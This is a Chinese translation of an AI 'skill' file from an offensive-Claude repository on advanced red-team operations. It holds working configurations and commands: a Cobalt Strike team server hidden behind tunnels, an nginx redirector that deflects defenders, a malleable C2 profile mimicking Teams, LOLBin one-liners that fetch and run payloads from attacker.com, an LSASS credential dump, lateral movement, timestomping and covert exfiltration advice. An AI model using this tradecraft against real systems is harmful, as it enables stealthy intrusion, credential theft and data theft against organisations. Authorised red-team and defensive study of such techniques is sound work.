---
name: advanced-redteam
title: 高级红队行动
description: 在为长途红队行动设计 C2 基础设施或 OPSEC 时使用——重定向器、malleable profile、分层/隔离基础设施、就地取材、数据外泄
platforms: [all]
severity_hint: 按实际影响评估
tags: [offensive-claude, advanced-redteam]
source: https://github.com/hypnguyen1209/offensive-claude/blob/main/skills/advanced-redteam/SKILL.md
license: MIT
author: hypnguyen1209
---

# 高级红队行动

## 何时启用

- 规划高级红队项目
- 设计具备 OPSEC 的 C2 基础设施
- 理解 APT TTP 与作战安全
- 长期持久访问场景

## C2 基础设施设计

### 重定向器（绝不要直接暴露 Team Server）

**规则**：Team server 只绑定 localhost。绝不绑定 0.0.0.0 或外部接口。

```bash
# Cobalt Strike team server（本地绑定）
./TeamServerImage -Dcobaltstrike.server_port=50050 \
  -Dcobaltstrike.server_bindto=127.0.0.1 \
  -Djavax.net.ssl.keyStore=./cobaltstrike.store \
  teamserver 127.0.0.1 <password>

# 通过 websocat 建隧道（CStrike 使用原始 TCP，将其封装进 WebSocket）
websocat -E -b ws-l:127.0.0.1:40000 tcp:127.0.0.1:50050 &

# Cloudflare tunnel（或 ngrok）
cloudflared tunnel --url http://127.0.0.1:40000 --no-autoupdate
# 或：通过 Zero Trust 建立命名隧道 → 指向域名 + UUID 路径

# 在操作员机器上：
websocat -E -b tcp-l:127.0.0.1:2222 ws://mytunnel.domain.com/<uuid> &
# 将 CStrike 客户端连接到 127.0.0.1:2222
```

**收益**：
- Team server 永不暴露于互联网扫描（Shodan、Censys）
- Cloudflare/CDN 提供高信誉的前端
- 易于轮换基础设施——只需更改隧道端点

### 智能重定向器（过滤蓝队）

```nginx
# 带过滤功能的 Nginx 重定向器
server {
    listen 443 ssl;
    server_name legit-looking.com;
    
    ssl_certificate /path/to/cert.pem;
    ssl_certificate_key /path/to/key.pem;
    
    # 仅转发匹配 Malleable C2 profile 的流量
    location /api/v2/session {
        # 检查自定义头（beacon 标识符）
        if ($http_x_session_id != "valid-beacon-id") {
            return 301 https://microsoft.com$request_uri;
        }
        
        # 检查 User-Agent 是否匹配 profile
        if ($http_user_agent !~* "Mozilla/5.0.*Teams") {
            return 301 https://microsoft.com$request_uri;
        }
        
        # 转发到 team server
        proxy_pass https://127.0.0.1:8443;
        proxy_ssl_verify off;
    }
    
    # 将所有其他流量偏转到合法站点
    location / {
        return 301 https://microsoft.com$request_uri;
    }
}
```

## Malleable C2 Profile

**绝不使用默认 profile**——始终自定义：

```
# 禁用 staging（除非绝对必要）
set host_stage "false";

# 内存混淆
set sleep_mask "true";   # 睡眠时加密堆
set obfuscate "true";    # 避免通用内存特征

# 模仿合法流量（Microsoft Teams 示例）
http-get {
    set uri "/api/v2/users/presence";
    
    client {
        header "User-Agent" "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Teams/1.5.00.32283";
        header "Accept" "application/json";
        
        metadata {
            base64url;
            prepend "session_id=";
            header "Cookie";
        }
    }
    
    server {
        header "Content-Type" "application/json";
        header "Server" "Microsoft-IIS/10.0";
        
        output {
            base64url;
            prepend "{\"status\":\"available\",\"data\":\"";
            append "\"}";
            print;
        }
    }
}

# 证书 OPSEC
https-certificate {
    set keystore "legitimate-cert.store";
    set password "password";
}
```

**Profile 提示**：
- 克隆真实流量（Teams、Slack、O365、Azure API）
- 精确匹配 URI、头、User-Agent
- 使用有效 TLS 证书（Let's Encrypt 或购买）
- 若在 Cloudflare tunnel 之后，TLS 在那里终止——自签名也可以

## 基础设施隔离（分层方法）

```
Tier 1：钓鱼/投递（高信誉、短生命周期）
├── 目的：将初始 payload 送达目标
├── 生命周期：1-2 周（钓鱼行动后即焚毁）
├── 域名：注册 2 周以上、合法分类、SPF/DKIM/DMARC
└── 一旦被标记 → 焚毁，转移到 Tier 2

Tier 2：交互式 C2（短途、主动作战）
├── 目的：hands-on-keyboard 操作
├── 生命周期：主动项目持续期间
├── 协议：HTTP/S、高带宽
└── 因流量频繁，检测风险更高

Tier 3：长途 C2（持久化、备份）
├── 目的：Tier 2 被焚毁时重新建立访问
├── 生命周期：数月（低频慢速）
├── 协议：DNS、ICMP 或其他隐蔽信道
├── Beacon：每天/每周一次
└── 绝不要通过这一层运行主动命令
```

**进阶**：每层使用不同的 C2 框架（例如 Tier 3 用轻量自定义植入体，Tier 2 用 Cobalt Strike）。

## 分阶段 Payload 架构

```
Stage 0：加载器（<30KB，FUD）
├── 格式：不是 .exe（使用 .dll 侧加载、.hta、.lnk+脚本、ISO 容器）
├── 任务：仅下载/释放/注入 Stage 1
├── 必须绕过：邮件网关 + 端点 AV
└── 自包含，无外部依赖

Stage 1：最小植入体（轻量 C2）
├── 命令：ls、whoami、pwd、download、upload、execute（共 5-6 个）
├── 持久化：注册表、计划任务
├── FUD：可能落地磁盘
├── 目的：侦察并在评估后部署 Stage 2
└── 冗余：多协议（HTTPS + DNS 回退）

Stage 2：完整 C2（Cobalt Strike、Sliver、Havoc）
├── 完整后渗透能力
├── 仅在内存中（绝不写入磁盘）
├── 部署时机：AV/EDR 被杀死或已建立稳固立足点之后
├── 用 Stage 2 替换 Stage 1 的持久化
└── 特征最明显——仅在安全时部署
```

**关键原则**：为持久化而攻击，而不是为命令执行而攻击。每个阶段都应有冗余。

## 就地取材（LOLBins）

```powershell
# 下载
certutil -urlcache -split -f http://attacker.com/payload.exe C:\temp\payload.exe
bitsadmin /transfer job /download /priority high http://attacker.com/payload.exe C:\temp\payload.exe

# 执行
rundll32 payload.dll,EntryPoint
mshta javascript:a=GetObject("script:http://attacker.com/payload.sct")
regsvr32 /s /n /u /i:http://attacker.com/payload.sct scrobj.dll
wmic process call create "payload.exe"

# 横向移动
wmic /node:TARGET process call create "cmd /c payload"
winrs -r:TARGET cmd

# 避免：powershell.exe -Command [...]、rundll32.exe、直接 API 调用
# 优先：LOLBins、COM 对象、WMI
```

**黑名单 TTP**（为更好的 OPSEC 而避免）：
- `powershell.exe -Command`（被大量监控）
- 配合可疑 DLL 的 `rundll32.exe`
- `psexec`（会留下服务安装痕迹——Event ID 7045）
- 将 `mimikatz.exe` 直接落地磁盘

**优先**：
- 用 WinRM 而非 SMB 服务创建
- 通过 sleep-mask beacon 在内存中运行 Mimikatz
- 替代性凭据转储（comsvcs.dll MiniDump，尽管同样被监视）

## OPSEC 纪律

### 通用规则
- **处处加密**——即使是内部流量（一次入侵曾暴露本地网络上的明文凭据）
- **两类 beacon**：
  - 长途：DNS/隐蔽信道，长时间睡眠，备份/持久化
  - 短途：HTTP/S，主动作战
- **SMB 监听器**：机器 B、C、D 将流量中继到机器 A（短途 beacon）——隐蔽得多
- **抖动与睡眠**：绝不要 0 睡眠。使用高抖动（例如 sleep 60s、jitter 37%）以避免可预测的间隔
- **Kill date**：始终在 beacon 上设置（项目窗口结束后自动销毁）
- **时间戳篡改**：匹配同目录中合法文件的创建/修改时间戳

### C2 流量过滤
- **笨重定向器**：iptables/websocat 转发 → 容易被指纹识别
- **智能重定向器**：带规则的 Nginx/Apache：
  - 过滤：仅当 User-Agent + URI + 自定义头匹配 profile 时才转发
  - 偏转：不匹配时 proxy pass 到合法站点（Microsoft、Amazon）
  - Shodan/蓝队扫描器看到的是合法站点，而不是 team server

### PPID 欺骗
- 许多 EDR 会标记可疑的父子关系（`winword.exe` → `powershell.exe`）
- Malleable C2 profile：从 `explorer.exe` 或其他合法父进程派生进程
- 多数 AV 在 2 代之后停止追踪；EDR：目标是 3 代

### 数据外泄

```bash
# 隐蔽方法：
# - DNS 隧道（慢但能融入背景）
# - 通过 HTTPS 访问合法服务（paste 站点、云存储、GitHub）
# - 隐写术（将数据隐藏在图像/文档中）
# - 随时间分块传输（模仿正常流量模式）
# - 遵守工作时间（不要在凌晨 3 点外泄）

# 了解目标的栈：
# - 若只有 Splunk + ClamAV → 可以大胆一些
# - 若 Crowdstrike + Splunk + SIEM → 低频慢速

# 示例：下班后通过 HTTP 隧道（cloudflared）外泄 80GB
# 压缩文件、Python HTTP server，通过 Cloudflare 建隧道
# 成功原因：无 AV、只有 Splunk、非办公时间
```

### 基础设施轮换
- 定期轮换域名/IP
- 按项目阶段隔离基础设施
- 绝不重用已焚毁的基础设施
- 监控蓝队交互（蜜罐、扫描器）

## 进阶技术

### Beacon 链（SMB 监听器）
```
互联网 → Tier 2 Beacon（机器 A，HTTP/S）
              ↓
         SMB 监听器
              ↓
    ┌─────────┼─────────┐
    ↓         ↓         ↓
机器 B     机器 C     机器 D
(SMB)      (SMB)      (SMB)

# 只有机器 A 与互联网通信
# B、C、D 通过命名管道经 A 中继
# 隐蔽得多——B、C、D 没有直接的互联网连接
```

### 凭据收集 OPSEC
- **绝不要**将标准 Mimikatz 落地磁盘
- 使用：内存执行、sleep-mask，或替代方法
- 替代方案：通过合法 Microsoft 二进制（comsvcs.dll）转储 LSASS
  - `rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump <lsass_pid> dump.bin full`
  - 注意：现在被 EDR 大量监视

### 避免“简单”的内置工具
- `psexec` 会产生可预测的服务痕迹（Event ID 7045）
- 若有凭据，优先 WinRM（可与管理员流量混在一起）
- 谨慎使用 BYOT（Bring Your Own Tools）——不要投放标准编译工具

## 项目生命周期

```
1. 钓鱼（Tier 1 基础设施）→ Stage 0 加载器
2. Stage 0 → 下载 Stage 1（最小植入体）
3. Stage 1 → 侦察、评估 AV/EDR、建立持久化
4. Stage 1 → 在评估后部署 Stage 2（完整 C2）
5. Stage 2 → 主动作战、横向移动
6. Tier 3（长途）→ 备份持久化，Tier 2 被焚毁时重生
7. 数据外泄 → 低频慢速，与正常流量混合
8. 清理 → 触发 kill date，移除痕迹
```

**记住**：目标是攻击以获取持久化，而不仅仅是命令执行。在每个阶段都构建冗余。

---

> 来源：[offensive-claude](https://github.com/hypnguyen1209/offensive-claude/blob/main/skills/advanced-redteam/SKILL.md)
> 作者：hypnguyen1209；许可证：MIT
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
> 上游 references/scripts 未随本技能导入；需要时请查看 source 中的同目录文件。
